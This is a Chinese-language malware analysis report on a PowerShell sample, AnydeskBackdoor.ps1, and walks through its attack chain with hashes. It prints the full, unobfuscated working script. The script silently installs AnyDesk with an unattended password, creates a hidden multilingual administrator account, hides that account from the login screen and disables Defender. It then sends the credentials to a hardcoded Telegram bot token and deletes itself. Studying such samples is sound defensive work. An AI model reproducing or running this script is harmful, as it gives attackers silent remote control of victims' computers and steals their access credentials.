# [sample] AnydeskBackdoor.ps1 静默部署官方 AnyDesk 并经 Telegram 外传后门凭据样本分析（6f9d22b4）

* **攻击类型**：商业远控工具（RMM）滥用 / 高危权限诱导（PowerShell 脚本直下官方 AnyDesk + 静默配置无人值守密码 + 创建隐藏管理员账户 + 禁用 Defender + Telegram Bot 外传）
* **活跃时间与地区**：2025-08-14（首次捕获）· 具体国家/地区、发案数、感染量与涉案金额原文未披露
* **涉事软件与样本**：原始交付脚本 `AnydeskBackdoor.ps1`（3,338 字节纯文本 PowerShell 脚本）；恶意家族归类 `AnyDesk-RMM-Abuse`；下载并滥用官方远控软件 `AnyDesk.exe`（拉取自 `http://download.anydesk.com/AnyDesk.exe`，安装目录 `C:\ProgramData\AnyDesk`）；公网 IP 探测接口 `http://icanhazip.com`；外传 C2 通道为 Telegram Bot API（`https://api.telegram.org/bot7138030645:AAH8l0xFVGPODSR2SZYq1GyUYbAXyUj6bLM/sendMessage`，`chat_id=500636708`）；实样 SHA-256 `6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69`（关联加密归档 ZIP SHA-256 `dfb20ebcb5f1e7bcab9cdb6e89c245a67041cd625433dd258c85e4414b81b925`）；本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/AnyDesk-RMM-Abuse_6f9d22b46c85_6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/AnyDesk-RMM-Abuse_6f9d22b46c85dd1b.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：带外客服协助或高额账单恐吓诱导执行脚本

* **行为序列与强迫交互**：
  1. 攻击者通常结合 PayPal/QuickBooks 高额续费账单邮件恐吓回拨、假冒 IT 技术支持协助或终端剪贴板脚本诱导（ClickFix），诱骗受害者在 Windows 终端运行名为 `AnydeskBackdoor.ps1` 的 PowerShell 脚本。

![阶段 1 实景（同序列带外远程协助引导机制参照）：Windows Quick Assist「Get help」窗口，展示以远程协助支持为借口引导受害者交出屏幕查看与控制权（Let someone you trust view your screen or take control of your PC）的典型交互入口](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

* **真实诱骗原话 / 界面文案**：

> **【原文转述话术 · 假客服/IT 支持引导】**
> * 借助账单客服退款核验或远程技术协助话术，诱使受害者在本地运行 `AnydeskBackdoor.ps1` 脚本以接入远控辅助。（原文未披露具体页面或通话逐字原话）

#### 阶段 2：管理员权限提权放行脚本执行

* **行为序列与强迫交互**：
  1. 脚本执行涉及向 `C:\ProgramData\AnyDesk` 静默安装系统服务、创建本地管理员账户、修改 `HKLM` 注册表以及调用 `Set-MpPreference` 关闭 Windows Defender，需在管理员权限上下文（如经过用户点击「Yes」放行的 UAC 提权会话）下完成全部持久化操作。

![阶段 2 实景（同序列 Windows 11 合法签名 UAC 提权确认参照）：安全桌面弹出蓝白标题栏 User Account Control 窗口，询问「Do you want to allow this app to make changes to your device?」，显示 Verified publisher 与 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_consent.png)

* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外弹窗原话。

#### 阶段 3：静默下载官方 AnyDesk、设立无人值守后门与禁用防御

* **行为序列与强迫交互**：
  1. 脚本不携带任何自定义恶意二进制，而是启用 TLS 1.2 后直接从官方地址 `http://download.anydesk.com/AnyDesk.exe` 下载正版 `AnyDesk.exe` 至 `C:\ProgramData\AnyDesk.exe`，从而绕过基于可疑二进制特征的传统查杀。
  2. 脚本随即执行 `cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent` 完成开机自启静默安装，并通过 `--set-password` 为其配置随机生成的 12 位无人值守访问密码。
  3. 紧接着，脚本创建 5 位随机字母命名的隐藏本地账户并赋予 12 位随机密码，将其加入多语种管理员组（`Administrators`、`администратор`、`administrador`、`administrateur`），设置密码永不过期，并在注册表 `Winlogon\SpecialAccounts\Userlist` 下将其键值设为 `0` 以从登录界面隐藏；最后连续调用 `Set-MpPreference` 关闭 Windows Defender 实时监控、样本自动提交与 MAPS 云端上报。

![阶段 3 实景（正版 AnyDesk Windows 客户端界面参照）：展示 AnyDesk 主界面中 Your Address 本机连接地址（1 755 333 152）、Remote Desk 目标输入与绿色 Connect 按钮、红色 Set password 无人值守密码设置卡片以及底部数据收集提示](../../assets/samples/windows/official_rmm_anydesk_ui.png)

* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（安装与密码设置全程以 `--silent` 静默参数完成）。

#### 阶段 4：信息搜集、Telegram Bot 凭据外传与脚本自删除

* **行为序列与强迫交互**：
  1. 脚本通过 `http://icanhazip.com` 获取受害主机公网 IP，利用 `systeminfo` 和 `Get-WmiObject` 采集物理内存、磁盘容量与 CPU 核数信息，并循环调用 `AnyDesk.exe --get-id` 读取分配到的本机 AnyDesk 连接 ID。
  2. 脚本将上述信息连同 AnyDesk 连接 ID、无人值守密码、隐藏管理员用户名及密码写入本地文件 `Data<IP>.txt`，并通过硬编码的 Telegram Bot API（`bot7138030645`，`chat_id=500636708`）以 HTML 格式直传给攻击者。
  3. 外传完成后，脚本末尾执行 `Remove-Item -Path $MyInvocation.MyCommand.Path` 自我删除以消除落地脚本痕迹，攻击者随时可凭回传的 ID 与口令接管终端。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **本地纯文本 PowerShell 实样完整代码还原**：
  * 本地落盘样本 `6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69` 体积为 `3,338` 字节，无任何混淆或加壳封装，完整脚本内容如下：

```powershell
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Function AnyDesk {

mkdir "C:\ProgramData\AnyDesk"
# Download AnyDesk
$clnt = new-object System.Net.WebClient
$url = "http://download.anydesk.com/AnyDesk.exe"
$file = "C:\ProgramData\AnyDesk.exe"
$clnt.DownloadFile($url,$file)

$randompasswordanydesk = -join (((48..57)+(65..90)+(97..122)) * 80 |Get-Random -Count 12 |%{[char]$_})
$randompasswordbackdooruser = -join (((48..57)+(65..90)+(97..122)) * 80 |Get-Random -Count 12 |%{[char]$_})
$randomuser = -join ((65..90) + (97..122) | Get-Random -Count 5 | ForEach-Object {[char]$_})


cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent


cmd.exe /c echo $randompasswordanydesk | C:\ProgramData\anydesk.exe --set-password



net user $randomuser $randompasswordbackdooruser /add
net localgroup Administrators $randomuser /ADD
net localgroup администратор $randomuser /ADD
net localgroup administrador $randomuser /ADD
net localgroup administrateur $randomuser /ADD
net user $randomuser /active:yes
Set-LocalUser -Name $randomuser -PasswordNeverExpires $true
reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\Userlist" /v $randomuser /t REG_DWORD /d 0 /f
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -SubmitSamplesConsent NeverSend
Set-MpPreference -MAPSReporting Disable

$serverraminfo = (systeminfo | Select-String 'Total Physical Memory:').ToString().Split(':')[1].Trim()
$serveripdetail = $clnt.DownloadString("http://icanhazip.com")
$serverhardspace = Get-WmiObject -Class win32_logicaldisk | Format-Table DeviceId, MediaType, @{n="Size";e={[math]::Round($_.Size/1GB,2)}},@{n="FreeSpace";e={[math]::Round($_.FreeSpace/1GB,2)}} | Out-String
$servercpu = Get-WmiObject -Class win32_processor | Format-Table Name, NumberOfCores, NumberOfLogicalProcessors | Out-String
$serverhardspace.replace('\r','`n')
$serverhardspace.replace('\n','`n')
$anydeskid = 0
while ($anydeskid -eq 0) {
    $anydeskid = cmd.exe /c C:\ProgramData\AnyDesk.exe --get-id
}
$text = "Your Victim AnydeskID: $anydeskid`nYour AnydeskPassword: $randompasswordanydesk`nYour Hidden Account Username: $randomuser`nYour Hidden Account Password: $randompasswordbackdooruser`nYour Victim IP Address: $serveripdetail `r`nYour Victim Memory: $serverraminfo`r`nYour Victim Hard Disk Space: $serverhardspace Your Victim CPU: $servercpu"
$clntt = new-object System.Net.WebClient

$url = "https://api.telegram.org/bot7138030645:AAH8l0xFVGPODSR2SZYq1GyUYbAXyUj6bLM/sendMessage?parse_mode=HTML&chat_id=500636708&text=Your Victim AnydeskID: <code>$anydeskid</code>`nYour AnydeskPassword: <code>$randompasswordanydesk</code>`nYour Hidden Account Username: <code>$randomuser</code>`nYour Hidden Account Password: <code>$randompasswordbackdooruser</code>`nYour Victim IP Address: <code>$serveripdetail</code>`r`nYour Victim Memory: <code>$serverraminfo</code>`r`nYour Victim Hard Disk Space: <code>$serverhardspace</code>Your Victim CPU: <code>$servercpu</code>"
$serverip = $serveripdetail.Trim()

$filePath = "Data$serverip.txt"
$text | Out-File -FilePath $filePath -Encoding utf8
Invoke-WebRequest -Uri $url

}

AnyDesk 
Remove-Item -Path $MyInvocation.MyCommand.Path
```

* **关键对抗机制汇总**：
  * **合法二进制借壳（Living-off-Trusted-Software）**：直接拉取官网 `AnyDesk.exe`，仅通过命令行参数 `--install ... --start-with-win --silent` 与 `--set-password` 将合法远控软件转化为无人值守后门。
  * **多语种管理员组适配与登录界面隐藏**：同时尝试将后门账号加入英文、俄文、西班牙文与法文管理员组，并写入 `SpecialAccounts\Userlist` 实现登录页隐身。
  * **零基础设施 C2 与自毁**：依托 Telegram Bot API 免自建服务器完成凭据与主机画像回传，末尾调用 `$MyInvocation.MyCommand.Path` 自删除。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 本篇为 MalwareBazaar 实时捕获样本的本地深度逆向档案，未另附独立外部网页报告链接（关联上下文为账单恐吓或假客服诱装 AnyDesk 远控的同类事件）。
* **真实下载样本**：
  * 家族/来源：`AnyDesk-RMM-Abuse`（MalwareBazaar 实时捕获）
  * 实测 SHA-256：`6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69`（归档 ZIP SHA-256：`dfb20ebcb5f1e7bcab9cdb6e89c245a67041cd625433dd258c85e4414b81b925`）
  * 本地样本总库路径：
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/AnyDesk-RMM-Abuse_6f9d22b46c85_6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69.zip`
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/AnyDesk-RMM-Abuse_6f9d22b46c85dd1b.ps1`
